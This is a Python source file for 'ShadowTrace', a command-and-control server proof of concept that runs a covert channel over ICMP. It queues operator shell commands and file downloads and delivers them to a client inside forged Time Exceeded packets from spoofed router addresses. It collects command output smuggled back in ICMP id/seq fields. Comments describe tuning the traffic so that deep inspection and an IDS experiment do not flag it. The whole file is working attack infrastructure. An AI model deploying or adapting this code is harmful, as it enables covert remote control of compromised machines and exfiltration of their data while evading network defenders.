#!/usr/bin/env python3
"""
ShadowTrace - C2 Server (quote-carrier PoC)
===========================================
Design: quote-carrier PoC (see README for an overview).  The carrier is the
Time Exceeded QUOTE PAYLOAD (downstream, 520B chunk = the RFC 1812
theoretical-max data part) plus the thin
ICMP.id/seq fields (upstream words + control); the machinery is minimal:
no session nonce, no fb word, no BOUND vocabulary, no REWIND, no type
bits, no window state, no adoption round trip, no SPOOF clamp.

  ICMP.id (16bit) = [flag 2bit | pos 14bit];  ICMP.seq per flag:
    REQ  (flag 0): seq = 0 -- ONLY the transfer-head badge poll carries
                   seq = 0x5354 (adoption + chunk 0 delivery in one probe)
    DATA (flag 1): seq = pure 2B upstream word at the DECLARED position
    FIN  (flag 2): seq = md5-short 16bit tag of the whole word stream
                   (the pos field carries the total word count w)
    PAD  (flag 3): non-carrier (0xDEAD pads / idle walk / markers) ->
                   Echo Reply, zero C2 processing

  Sessions are per-src_ip, at most one, serial.  The server is STATELESS
  for both directions: a REQ(pos) is answered with chunk pos whenever
  pos < total (idempotent, order-free), a DATA probe stores its word at the
  declared position (idempotent overwrite), and the FIN assembles words
  0..w-1, verifies the tag, prints, deletes the session.  Run boundaries
  need no server state at all: pos is continuous across runs.

  Downstream chunk 0 = ASCII header: "SAVE <name> <size> <md5>" (dl task)
  or "EXEC <size>" (command task -- the header accounting
  is unified for both modes).

  Quote construction (sec 2.4): inner quote = COMPLETE mirror of the probe
  (inner IP.id = the probe's outer IP.id as received; inner ICMP id/seq =
  the probe's own pair) -> passes quote-vs-request deep inspection by
  construction.  Outer: spoof source (cyclic /24, sec 5.3), ttl = 64 - hop
  (frozen gradient), unused 4B = ZERO (nothing is carried there), IP.id =
  per-destination kernel counter (guard 12).

  Upstream TE hop is derived from the probe's DECLARED position
  (hop = (pos mod run) // 3) -- the client's acceptance predicate expects
  exactly that spoof source.  The server needs REAL_HOPS for the run
  arithmetic (it must match the client's argument).

Usage:
  sudo python3 server.py <SERVER_IP> <REAL_HOPS> [--debug]
      [--spoof-exclude octets]
  <REAL_HOPS> = destination-inclusive hop count client -> C2 (1..29),
  the same value the client was started with.
"""

from scapy.all import IP, ICMP, Raw, send, sniff, conf
from dataclasses import dataclass, field
import struct
import sys
import os
import time
import secrets
import hashlib
import threading
from datetime import datetime

BANNER_ART = r"""
   _____ __              __                    _________ 
  / ___// /_  ____ _____/ /___ _      __      / ____/__ \
  \__ \/ __ \/ __ `/ __  / __ \ | /| / /_____/ /    __/ /
 ___/ / / / / /_/ / /_/ / /_/ / |/ |/ /_____/ /___ / __/ 
/____/_/ /_/\__,_/\__,_/\____/|__/|__/      \____//____/ 
                                                         
"""


# ========== Color output ==========
class C:
    RED    = "\033[91m"; GREEN  = "\033[92m"; YELLOW = "\033[93m"
    BLUE   = "\033[94m"; CYAN   = "\033[96m"; RESET  = "\033[0m"; BOLD = "\033[1m"

# ========== Output verbosity ==========
# QUIET IS THE DEFAULT: session/command lines (SRV/CLI/CFG) only; per-packet
# receipt logs (RX/TX) are dropped.  --debug restores legacy output (frozen).
LOG_DEBUG = False
KEEP_TAGS = frozenset({"SRV", "CLI", "CFG"})

def set_debug(v: bool = True):
    global LOG_DEBUG
    LOG_DEBUG = v

def log(tag, msg, color=C.RESET):
    if not LOG_DEBUG and tag not in KEEP_TAGS:
        return
    ts = datetime.now().strftime("%H:%M:%S.%f")[:-3]
    print(f"{color}[{ts}] [{tag}]{C.RESET} {msg}")

# ========== Protocol constants (SPECIFICATION.md sec 2) ==========
FLAG_REQ  = 0
FLAG_DATA = 1
FLAG_FIN  = 2
FLAG_PAD  = 3

FLAG_NAMES = ["REQ ", "DATA", "FIN ", "PAD "]

BADGE   = 0x5354   # transfer-head poll probe = (REQ, pos 0, seq 0x5354)
PAD_ID  = 0xDEAD   # the PAD representative (upper 2bit = 3 naturally)

MAX_HOPS        = 30
DOWN_CHUNK_SIZE = 520    # downstream slice size (RFC 1812 theoretical max:
                         # 576B outer IP - 56B outer+quote headers; reaches
                         # TE_PAYLOAD_MAX exactly -> outer IP total = 576B)
UP_WORD_SIZE    = 2
POS_SPACE       = 0x3FFF + 1     # 14bit positions = 16384
TE_PAYLOAD_FLOOR = 64    # min TE quote payload (= probe payload 00x64; every TE
                         # inner quote >= 92B = a real kernel TE of our probe,
                         # sec 12.13 / 14)
TE_PAYLOAD_MAX   = 520   # RFC 1812 576B boundary - 56B outer+quote headers
                         # (= the inner DATA part cap; chunks reach it exactly)
WALK_TAIL_TTL    = 120.0 # sec: post-FIN walk-tail memory for pad replies (12.14)


# ========== Carrier encode / decode (sec 2.1) ==========

def encode_id(flag: int, pos: int) -> int:
    return ((flag & 0x3) << 14) | (pos & 0x3FFF)

def decode_id(icmp_id: int) -> tuple[int, int]:
    return (icmp_id >> 14) & 0x3, icmp_id & 0x3FFF

def xfer_tag(data: bytes) -> int:
    """FIN integrity tag (sec 2.2): md5 of the assembled word stream,
    shortened to the first 16bit (no 0x5354 exclusion -- the badge lives in
    REQ-seq space)."""
    return struct.unpack(">H", hashlib.md5(data).digest()[:2])[0]


# ========== Spoof source cycle (sec 5.3) ==========

def build_spoof_cands(d: int, exclude: frozenset[int] = frozenset()) -> list[int]:
    """
    The server /24 candidates = {1..254} minus d itself (and any
    --spoof-exclude octets), as a d+1-starting ring.  WALK_HOPS <= 29 < the
    candidate count => run-internal spoof sources are ALWAYS unique, for
    any d (no SPOOF clamp; spec 5.3).
    """
    return [o for o in (list(range(d + 1, 255)) + list(range(1, d)))
            if o not in exclude]

def spoof_ip(prefix: str, cands: list[int], hop: int) -> str:
    return f"{prefix}.{cands[hop % len(cands)]}"


# ========== Session state (sec 3: the minimal set) ==========

@dataclass
class Session:
    chunks: list                        # downstream chunk stream (0 = header line)
    total: int                          # number of downstream chunks
    direction: str = "DOWN"             # DOWN -> UP (first DATA probe)
    words: dict = field(default_factory=dict)   # declared pos -> 2B word
    last_hop: int = 0                   # walk cursor: hop of the last served
                                        # carrier position (pad-reply rule 12.14)


# ========== Server main class ==========

class ShadowTraceServer:
    def __init__(self, server_ip: str, real_hops: int,
                 spoof_exclude: frozenset[int] = frozenset()):
        if not (1 <= real_hops <= MAX_HOPS - 1):
            log("CFG", f"ERROR: REAL_HOPS must be 1..{MAX_HOPS - 1} "
                       f"(got {real_hops}; walk hops = {MAX_HOPS - 1} - "
                       f"(REAL_HOPS-1) must stay >= 1)", C.RED)
            sys.exit(1)
        self.server_ip = server_ip
        self.real_hops = real_hops
        self.real_base = real_hops - 1
        self.walk_hops = (MAX_HOPS - 1) - self.real_base
        self.cpw = self.walk_hops * 3                  # positions per run

        oct4 = int(server_ip.split(".")[-1])
        self._spfx = ".".join(server_ip.split(".")[:3])
        self._cands = build_spoof_cands(oct4, spoof_exclude)
        if spoof_exclude:
            log("CFG", f"Spoof exclude octets: {sorted(spoof_exclude)} "
                       f"({len(self._cands)} candidates)", C.RED)

        self.command_queue: list = []
        self.queue_lock = threading.Lock()
        self.sessions: dict[str, Session] = {}         # key: client src_ip
        # walk tail (sec 12.14): src -> (last carrier hop, monotonic time).
        # Kept after the session is destroyed (FIN) so the pads of the final
        # walk row still get the fake-router TE (row uniformity).
        self._walk_tails: dict[str, tuple] = {}
        # guard 12: per-destination kernel-like +1 counter for OUR outgoing
        # IP.id (TE outer + Echo Reply); never carries session data.
        self._ipid_counters: dict[str, int] = {}

        self.stats = {"tx_packets": 0, "rx_packets": 0, "sessions": 0,
                      "transfers_done": 0}

    # ---- guard 12: kernel-counter outer IP.id ----

    def _next_ipid(self, dst: str) -> int:
        c = self._ipid_counters.get(dst)
        if c is None:
            c = secrets.randbelow(0xFFFF)
        c = (c + 1) & 0xFFFF
        self._ipid_counters[dst] = c
        return c

    def _spoof(self, hop: int) -> str:
        return spoof_ip(self._spfx, self._cands, hop)

    # ---- Downstream stream builders (sec 3.2: unified header accounting) ----

    def _split_command(self, cmd: str) -> list:
        """Command task: chunk 0 = the 'EXEC <size>' header LINE only (sec
        3.2 / 12.13: no pre-padding -- the TX floor pads the wire), the
        body follows as 520B slices from chunk 1."""
        body = cmd.encode("utf-8")
        header = f"EXEC {len(body)}\n".encode("ascii")
        chunks = [header]
        chunks += [body[i:i + DOWN_CHUNK_SIZE]
                   for i in range(0, len(body), DOWN_CHUNK_SIZE)]
        return chunks

    @staticmethod
    def _dl_header(save_name: str, size: int, md5hex: str) -> bytes:
        """Chunk 0: the ascii header LINE (frozen content; sec 12.13 -- the
        pre-padding is abolished, the TX floor pads the wire)."""
        line = f"SAVE {os.path.basename(save_name)} {size} {md5hex}\n"
        return line.encode("ascii")

    def _queue_download(self, argstr: str):
        parts = argstr.split(maxsplit=1)
        if not parts:
            print("  usage: dl <attacker_path> [save_name]")
            return
        path = parts[0]
        save_name = (os.path.basename(parts[1].strip()) if len(parts) > 1
                     else os.path.basename(path))
        if not save_name or any(ch in save_name for ch in " /\\"):
            print("  dl: invalid save_name (basename only)")
            return
        if not os.path.isfile(path):
            print(f"  dl: no such file: {path}")
            return
        try:
            with open(path, "rb") as fh:
                data = fh.read()
        except OSError as exc:
            print(f"  dl: read error: {exc}")
            return
        payload = self._dl_header(save_name, len(data), hashlib.md5(data).hexdigest())
        chunks = [payload] + [data[i:i + DOWN_CHUNK_SIZE]
                              for i in range(0, len(data), DOWN_CHUNK_SIZE)]
        nchunks = len(chunks)
        if nchunks > POS_SPACE:
            print(f"  dl: {nchunks} chunks exceed the 14bit pos space ({POS_SPACE})")
            return
        if max(len(c) for c in chunks) > TE_PAYLOAD_MAX:
            print(f"  dl: chunk exceeds the TE quote payload cap ({TE_PAYLOAD_MAX}B)")
            return
        with self.queue_lock:
            self.command_queue.append(("dl", chunks, save_name))
        log("CLI", f"Queued DOWNLOAD: '{save_name}' ({len(data)}B, "
                   f"{nchunks} chunks)", C.GREEN)

    # ---- Time Exceeded construction (quote complete mirror, sec 2.4) ----

    def _send_time_exceeded(self, probe, hop: int, chunk: bytes):
        """
        Time Exceeded with a quoted copy of the received probe (mirror:
        inner IP.id = the probe's outer IP.id as received; inner ICMP id/seq
        = the probe's own pair -- the RFC 792 fidelity the client's sec 2.4
        filter verifies).  The outer unused 4B are ZERO (nothing is carried
        there).  Outer: spoof source (cyclic /24, sec 5.3), ttl = 64 - hop
        (frozen gradient, sec 5.2), IP.id = per-destination kernel counter
        (guard 12).
        Quote payload floor/cap (sec 12.13): short payloads are zero-padded
        to TE_PAYLOAD_FLOOR (64B = the probe payload size, so every TE inner
        quote is >= 92B -- the size of a real kernel TE of our probe); the
        cap is TE_PAYLOAD_MAX (520B = the RFC 1812 inner-data-part boundary,
        reached exactly by DOWN_CHUNK_SIZE chunks -> outer IP total 576B).
        """
        dst_ip   = probe[IP].src
        sproof   = self._spoof(hop)
        payload = chunk if len(chunk) >= TE_PAYLOAD_FLOOR \
            else chunk.ljust(TE_PAYLOAD_FLOOR, b"\x00")
        if len(payload) > TE_PAYLOAD_MAX:
            log("RX", f"TE quote payload {len(payload)}B > cap {TE_PAYLOAD_MAX}B "
                      f"(truncated; chunk construction should prevent this)", C.RED)
            payload = payload[:TE_PAYLOAD_MAX]

        inner_ip   = IP(src=dst_ip, dst=self.server_ip,
                        ttl=probe[IP].ttl, id=probe[IP].id & 0xFFFF)
        inner_icmp = ICMP(type=8, code=0,
                          id=probe[ICMP].id & 0xFFFF, seq=probe[ICMP].seq & 0xFFFF)
        inner      = inner_ip / inner_icmp / Raw(load=payload)

        outer = (IP(src=sproof, dst=dst_ip, id=self._next_ipid(dst_ip), ttl=64 - hop)
                 / ICMP(type=11, code=0) / inner)
        send(outer, verbose=0)
        self.stats["tx_packets"] += 1
        log("TX", f"Time-Exceeded src={sproof} (+{hop+1}, ttl={64 - hop}) -> {dst_ip} "
                  f"quote id=0x{probe[ICMP].id & 0xFFFF:04x} "
                  f"seq=0x{probe[ICMP].seq & 0xFFFF:04x} {len(payload)}B", C.GREEN)

    def _send_echo_reply(self, probe, reason: str):
        """
        Echo Reply (frozen guard 7/8 semantics): reverse TTL gradient ttl =
        65 - arrived ttl; plain-ping shape; outer IP.id = kernel counter.

        (2026-11-19 wire rev, ER payload mirror -- spec sec 17): the reply
        echoes the probe payload like a real kernel ping responder.  For our
        probes (00 x 64, IP total 92B) the ER is IP total 92B, matching the
        real Windows tracert destination row; previously the ER was IP 28B
        (payload 0) -- the residual found by the IDS experiment (2026-11-17,
        spec sec 7 ledger).  Carrier fields (id/seq reflection, ttl
        gradient) are unchanged; the payload is not a carrier.
        """
        ttl = max(3, 65 - probe[IP].ttl)
        payload = bytes(probe[Raw].load) if probe.haslayer(Raw) else b""
        pkt = IP(src=self.server_ip, dst=probe[IP].src, ttl=ttl,
                 id=self._next_ipid(probe[IP].src)) \
              / ICMP(type=0, id=probe[ICMP].id, seq=probe[ICMP].seq)
        if payload:
            pkt = pkt / Raw(load=payload)
        send(pkt, verbose=0)
        self.stats["tx_packets"] += 1
        log("TX", f"Echo Reply    src={self.server_ip} (ttl={ttl}, "
                  f"mirror {len(payload)}B) -> {probe[IP].src} ({reason})", C.CYAN)

    # ---- Badge poll / adoption (sec 3.1 step 1) ----

    # ---- walk-tail pad-reply rule (sec 12.14) ----

    def _walk_reply_hop_limit(self, src: str):
        """The last carrier hop of the walk a pad belongs to: the live
        session's serving cursor, or the post-FIN walk tail.  None = no walk
        context (pads get the plain Echo Reply, guard 7)."""
        sess = self.sessions.get(src)
        if sess is not None:
            return sess.last_hop
        tail = self._walk_tails.get(src)
        if tail is not None and time.monotonic() - tail[1] <= WALK_TAIL_TTL:
            return tail[0]
        return None

    def _handle_badge(self, probe, src: str):
        """
        (REQ, pos 0, seq 0x5354): adoption probe.  No session + queue
        non-empty -> adopt (pop the queue, TE chunk 0).  No session + queue
        empty -> Echo Reply (idle traceroute completes at the destination,
        guard 7).  Existing session -> RE-ADOPT the same transfer (no queue
        pop): chunk 0 re-delivered, upstream state reset -- this covers both
        a lost chunk-0 TE (retransmit) and a client restart (spec 3.3).
        """
        sess = self.sessions.get(src)
        if sess is not None:
            sess.direction = "DOWN"
            sess.words = {}
            sess.last_hop = 0
            log("SRV", f"Badge on existing session from {src}: re-adopt "
                       f"(chunk 0 re-delivered, upstream reset)", C.CYAN)
            self._send_time_exceeded(probe, 0, sess.chunks[0])
            return

        with self.queue_lock:
            if not self.command_queue:
                # guard 7 (frozen rule): a live trace destination answers
                # every probe; an idle queue = no C2 stance, plain ping only.
                log("SRV", "Queue empty; badge echoed as plain ping "
                           "(idle traceroute completes at the destination).", C.BLUE)
                self._send_echo_reply(probe, "idle badge (plain ping)")
                return
            task = self.command_queue.pop(0)    # ('dl', bytes, label) or str cmd

        if isinstance(task, tuple):
            chunks = task[1]                    # pre-built chunk list (dl)
            label = f"[DOWNLOAD] {task[2]} ({sum(len(c) for c in chunks[1:])}B payload)"
        else:
            chunks = self._split_command(task)
            label = f"'{task[:60]}'"
        if len(chunks) > POS_SPACE:
            log("SRV", f"Task needs {len(chunks)} chunks > pos space; dropped.", C.RED)
            return
        self.sessions[src] = Session(chunks=chunks, total=len(chunks))
        self._walk_tails.pop(src, None)     # a new walk resets the tail
        self.stats["sessions"] += 1
        log("SRV", f"New session {src}: {label} -> {len(chunks)} chunks / "
                   f"{(len(chunks) + self.cpw - 1) // self.cpw} run(s)", C.GREEN)
        self._send_time_exceeded(probe, 0, chunks[0])

    # ---- Downstream serving (stateless, sec 3) ----

    def _serve_req(self, sess: Session, probe, pos: int):
        """REQ(pos): answer with chunk pos whenever pos < total (idempotent,
        order-free; the position is declared by the probe, spec 3)."""
        hop = (pos % self.cpw) // 3
        if sess.direction != "DOWN":
            log("RX", f"REQ pos={pos} while direction={sess.direction} "
                      f"(serving anyway: downstream re-walk after resume)", C.YELLOW)
        sess.last_hop = hop
        self._send_time_exceeded(probe, hop, sess.chunks[pos])
        log("RX", f"REQ pos={pos} -> chunk {pos} ({len(sess.chunks[pos])}B)", C.YELLOW)

    # ---- Upstream receive (stateless positions, sec 3) ----

    def _upstream_word(self, sess: Session, probe, pos: int, seq: int):
        """DATA probe: store the word at its DECLARED position (idempotent
        overwrite; out-of-order arrival is harmless) and mirror-quote it."""
        hop = (pos % self.cpw) // 3
        if pos in sess.words:
            log("RX", f"Duplicate upstream word at pos {pos}; idempotent overwrite", C.YELLOW)
        sess.words[pos] = seq
        sess.last_hop = hop
        log("RX", f"Upstream word pos={pos} seq=0x{seq:04x} -> stored", C.YELLOW)
        self._send_time_exceeded(probe, hop, b"")

    def _finalize(self, sess: Session, probe, w: int, tag: int, src: str):
        """
        FIN probe ([FIN|w], seq = tag): assemble words 0..w-1, verify the
        md5-short 16bit tag.  Gaps / tag mismatch => result discarded +
        session deleted (no mis-execution).  The FIN is answered with a TE
        quote mirror in every case (spec 2.3).
        """
        k_eff = (w % self.cpw) or self.cpw       # the FIN's slot in its run
        hop_fin = k_eff // 3

        def _te():
            self._send_time_exceeded(probe, hop_fin, b"")

        def _done():
            # walk tail (sec 12.14): the final walk row's pads still get the
            # fake-router TE after the session is destroyed.
            self._walk_tails[src] = (hop_fin, time.monotonic())
            self.sessions.pop(src, None)

        if not (1 <= w <= POS_SPACE - 1):
            log("SRV", f"FIN declares impossible word count w={w}; result discarded.", C.RED)
            _te()
            _done()
            return
        missing = [p for p in range(w) if p not in sess.words]
        if missing:
            log("SRV", f"FIN with word gaps ({len(missing)}/{w} missing): "
                       f"{missing[:16]}...; result discarded, session deleted", C.RED)
            _te()
            _done()
            return
        data = b"".join(struct.pack(">H", sess.words[p]) for p in range(w))
        calc = xfer_tag(data)
        if calc != tag:
            log("SRV", f"FIN tag mismatch (calc 0x{calc:04x} vs probe 0x{tag:04x}); "
                       f"result discarded, session deleted (no mis-execution)", C.RED)
            _te()
            _done()
            return

        decoded = data.decode("utf-8", errors="replace").rstrip("\x00")
        self.stats["transfers_done"] += 1
        print(f"\n{C.BLUE}{'='*60}{C.RESET}")
        print(f"{C.BOLD}{C.BLUE}[RESULT from {src}]{C.RESET}")
        print(f"{C.BLUE}{'='*60}{C.RESET}")
        print(decoded)
        print(f"{C.BLUE}{'='*60}{C.RESET}\n")

        _te()
        _done()
        log("SRV", f"Transfer complete from {src} ({w} words, tag 0x{tag:04x} OK). "
                   f"Session destroyed.", C.GREEN)

    # ---- Receive dispatch (sec 2.3 response table) ----

    def handle_packet(self, pkt):
        if not (pkt.haslayer(ICMP) and pkt[ICMP].type == 8 and
                pkt.haslayer(IP) and pkt[IP].dst == self.server_ip):
            return

        src     = pkt[IP].src
        icmp_id = pkt[ICMP].id & 0xFFFF
        seq     = pkt[ICMP].seq & 0xFFFF
        flag, pos = decode_id(icmp_id)
        self.stats["rx_packets"] += 1

        # 1. Non-carrier probes (PAD-flag pads / phase-1 / markers -- includes
        #    0xDEAD).  Walk rule (sec 12.14, rev 4 = 2026-11-19): a pad whose
        #    row IS the walk's last carrier hop (live session cursor or
        #    post-FIN tail row) is answered by the FAKE ROUTER (quote-mirror
        #    TE, the row's spoof src) -- the FIN row's own pads stay uniform
        #    TE.  Rows BELOW the last carrier hop are never fake-router
        #    material post-FIN: pads of a LATER walk (e.g. idle pads, hop 0)
        #    must not inherit the previous walk's tail (rev 3 era over-catch
        #    made idle TTL3 rows TE-mixed for ~120s after a FIN -- spec 17.6
        #    finding).  The walk's terminal row (last carrier hop + 1 = the
        #    destination-discovery row) and session-less pads get the plain
        #    Echo Reply (guard 7).
        if flag == FLAG_PAD:
            hop_pad = pkt[IP].ttl - 1      # arrival ttl = sent - real_base
            limit = self._walk_reply_hop_limit(src)
            if limit is not None and hop_pad == limit:
                self._send_time_exceeded(pkt, hop_pad, b"")
                log("RX", f"PAD probe on walk row (hop {hop_pad} == {limit}): "
                          f"fake-router TE", C.YELLOW)
            else:
                self._send_echo_reply(pkt, "traceroute ping (pad/phase-1)")
            return

        # 2. Transfer-head badge poll -> adoption / re-adoption (sec 3.1).
        if flag == FLAG_REQ and pos == 0 and seq == BADGE:
            self._handle_badge(pkt, src)
            return

        # 3. Session probes: no session -> plain ping (unknown probe, sec 3.3).
        sess = self.sessions.get(src)
        if sess is None:
            log("RX", f"Probe id=0x{icmp_id:04x} from {src} without session: "
                      f"Echo Reply (plain ping)", C.YELLOW)
            self._send_echo_reply(pkt, "unknown probe (no session)")
            return

        if flag == FLAG_REQ:
            if pos < sess.total:
                self._serve_req(sess, pkt, pos)
            else:
                # stale / out-of-range defense (spec 2.3): non-carrier reply.
                log("RX", f"Out-of-range REQ pos={pos} >= total {sess.total} "
                          f"from {src}: Echo Reply", C.YELLOW)
                self._send_echo_reply(pkt, f"out-of-range REQ (pos {pos} >= {sess.total})")
        elif flag == FLAG_DATA:
            if sess.direction == "DOWN":
                sess.direction = "UP"
                log("SRV", f"First upstream word from {src}; downstream closed, "
                           f"direction -> UP", C.CYAN)
            self._upstream_word(sess, pkt, pos, seq)
        elif flag == FLAG_FIN:
            self._finalize(sess, pkt, pos, seq, src)
        else:
            self._send_echo_reply(pkt, "unhandled probe (plain ping)")

    # ---- CLI ----

    def cli_thread(self):
        print(f"\n{C.BOLD}=== ShadowTrace C2 Server CLI ==={C.RESET}")
        print("Type a command and press Enter -> sent on client's next poll")
        print("  'dl <path> [save_name]': queue a file download (downloader mode)")
        print("  'stats'  : show statistics")
        print("  'sessions': list active sessions")
        print("  'queue'  : show command queue")
        print("  'clear'  : clear command queue")
        print("  'drop [src|all]': delete active session(s) (client re-badges)")
        print("  'exit'   : quit\n")

        while True:
            try:
                cmd = input(f"{C.GREEN}C2>{C.RESET} ").strip()
                if not cmd:
                    continue
                if cmd == "stats":
                    print(f"  TX packets     : {self.stats['tx_packets']}")
                    print(f"  RX packets     : {self.stats['rx_packets']}")
                    print(f"  Sessions       : {self.stats['sessions']}")
                    print(f"  Transfers done : {self.stats['transfers_done']}")
                elif cmd.startswith("dl ") or cmd == "dl":
                    self._queue_download(cmd[2:].strip())
                elif cmd == "sessions":
                    if not self.sessions:
                        print("  (none)")
                    for src, s in self.sessions.items():
                        print(f"  {src} direction={s.direction} chunks={s.total} "
                              f"words={len(s.words)}")
                elif cmd == "queue":
                    with self.queue_lock:
                        print("  (empty)" if not self.command_queue else
                              "\n".join(f"  [{i}] " +
                                        (f"[DOWNLOAD] {c[2]} ({len(c[1])}B payload)"
                                         if isinstance(c, tuple) else c)
                                        for i, c in enumerate(self.command_queue)))
                elif cmd == "clear":
                    with self.queue_lock:
                        self.command_queue.clear()
                    print("  Queue cleared.")
                elif cmd == "drop" or cmd.startswith("drop "):
                    arg = cmd[4:].strip()
                    with self.queue_lock:
                        pass
                    if not arg or arg == "all":
                        n = len(self.sessions)
                        self.sessions.clear()
                        print(f"  Dropped {n} session(s).")
                    else:
                        hit = [s for s in self.sessions if s.startswith(arg)]
                        for s in hit:
                            self.sessions.pop(s, None)
                        print(f"  Dropped {len(hit)} session(s) matching '{arg}'.")
                elif cmd == "exit":
                    os._exit(0)
                else:
                    if len(cmd.encode("utf-8")) > (POS_SPACE - 1) * DOWN_CHUNK_SIZE:
                        print(f"  command too large for the 14bit pos space")
                        continue
                    with self.queue_lock:
                        self.command_queue.append(cmd)
                    log("CLI", f"Queued: '{cmd}'", C.GREEN)
            except (EOFError, KeyboardInterrupt):
                os._exit(0)

    def run(self):
        if os.geteuid() != 0:
            print(f"{C.RED}[ERROR] Root privileges required (sudo){C.RESET}")
            sys.exit(1)

        # The OS must not answer the probes itself (frozen rule): without
        # this, an Echo Reply and the server's response would double-answer.
        SYSCTL_PATH = "/proc/sys/net/ipv4/icmp_echo_ignore_all"
        try:
            with open(SYSCTL_PATH) as f:
                _original_icmp_ignore = f.read().strip()
            with open(SYSCTL_PATH, "w") as f:
                f.write("1\n")
            log("SRV", "icmp_echo_ignore_all set to 1 (OS auto-reply disabled)", C.CYAN)
        except OSError as e:
            log("SRV", f"WARNING: could not set icmp_echo_ignore_all: {e}", C.RED)
            _original_icmp_ignore = None

        def _restore_icmp():
            if _original_icmp_ignore is not None:
                try:
                    with open(SYSCTL_PATH, "w") as f:
                        f.write(_original_icmp_ignore + "\n")
                    log("SRV", f"icmp_echo_ignore_all restored to {_original_icmp_ignore}", C.CYAN)
                except OSError:
                    pass

        import atexit
        atexit.register(_restore_icmp)

        conf.verb = 0
        print(f"\n{C.CYAN}{BANNER_ART}{C.RESET}")
        print(f"{C.BOLD}{C.CYAN}ShadowTrace C2 Server (quote-carrier PoC){C.RESET}")
        print(f"  Server IP      : {self.server_ip}")
        print(f"  Real hops      : {self.real_hops} (real_base {self.real_base}, "
              f"walk hops {self.walk_hops}, {self.cpw} positions/run -- "
              f"MUST match the client)")
        print(f"  Spoof sources  : cyclic /24 from octet {self._cands[0]} "
              f"({len(self._cands)} candidates, wrap-safe, no clamp)")
        print(f"  Carrier        : id=[flag 2|pos 14] + seq per flag; downstream = "
              f"TE quote payload floor {TE_PAYLOAD_FLOOR}B / cap {TE_PAYLOAD_MAX}B "
              f"(chunk 0 = SAVE/EXEC header line)")
        print(f"  Quote          : complete mirror of the probe (deep-inspection "
              f"pass by construction); outer unused 4B = zero")
        print(f"  Serving        : stateless declared positions (REQ chunk pos / "
              f"DATA word pos / FIN assemble+tag check)")
        print(f"  FIN            : [FIN|w] + md5-short 16bit integrity tag")
        print(f"  OS ICMP reply  : disabled (icmp_echo_ignore_all=1, restored on exit)\n")

        t = threading.Thread(target=self.cli_thread, daemon=True)
        t.start()

        log("SRV", "Sniffing ICMP Echo Requests (lfilter, no BPF)...", C.CYAN)

        def _is_any_echo(pkt) -> bool:
            return (pkt.haslayer(ICMP) and pkt[ICMP].type == 8 and
                    pkt.haslayer(IP) and pkt[IP].dst == self.server_ip)

        sniff(lfilter=_is_any_echo, prn=self.handle_packet, store=0)


def parse_args(argv: list[str]):
    server_ip = None
    real_hops = None
    exclude: set[int] = set()
    i = 0
    while i < len(argv):
        a = argv[i]
        if a == "--spoof-exclude":
            i += 1
            if i >= len(argv):
                print("ERROR: --spoof-exclude needs an octet list (e.g. 2,7)")
                sys.exit(1)
            try:
                exclude = {int(o) for o in argv[i].split(",") if o.strip() != ""}
            except ValueError:
                print("ERROR: --spoof-exclude octets must be integers")
                sys.exit(1)
        elif server_ip is None:
            server_ip = a
        elif real_hops is None:
            try:
                real_hops = int(a)
            except ValueError:
                print(f"ERROR: REAL_HOPS must be an integer (got {a!r})")
                sys.exit(1)
        else:
            print(f"ERROR: unexpected argument {a!r}")
            sys.exit(1)
        i += 1
    if server_ip is None or real_hops is None:
        return None
    return server_ip, real_hops, frozenset(exclude)


if __name__ == "__main__":
    set_debug("--debug" in sys.argv[1:])
    argv = [a for a in sys.argv[1:] if a not in ("--debug", "--quiet")]
    parsed = parse_args(argv)
    if parsed is None:
        print(f"Usage: sudo python3 {sys.argv[0]} <SERVER_IP> <REAL_HOPS> "
              f"[--debug] [--spoof-exclude octets]")
        print(f"  e.g.: sudo python3 {sys.argv[0]} 192.168.1.100 3")
        print(f"  <REAL_HOPS>: destination-inclusive hop count client -> C2 "
              f"(1..{MAX_HOPS - 1}); must match the client's argument")
        print(f"  --spoof-exclude: /24 4th octets the spoof cycle must skip "
              f"(comma separated; must match the client)")
        print(f"  --debug: legacy full-verbose log (default is quiet: SRV/CLI/CFG only)")
        print(f"  SPECIFICATION.md: quote-carrier PoC design "
              f"(stateless serving; no nonce/fb/BOUND/REWIND; cyclic /24 spoof)")
        sys.exit(1)

    server_ip, real_hops, exclude = parsed
    ShadowTraceServer(server_ip, real_hops, spoof_exclude=exclude).run()
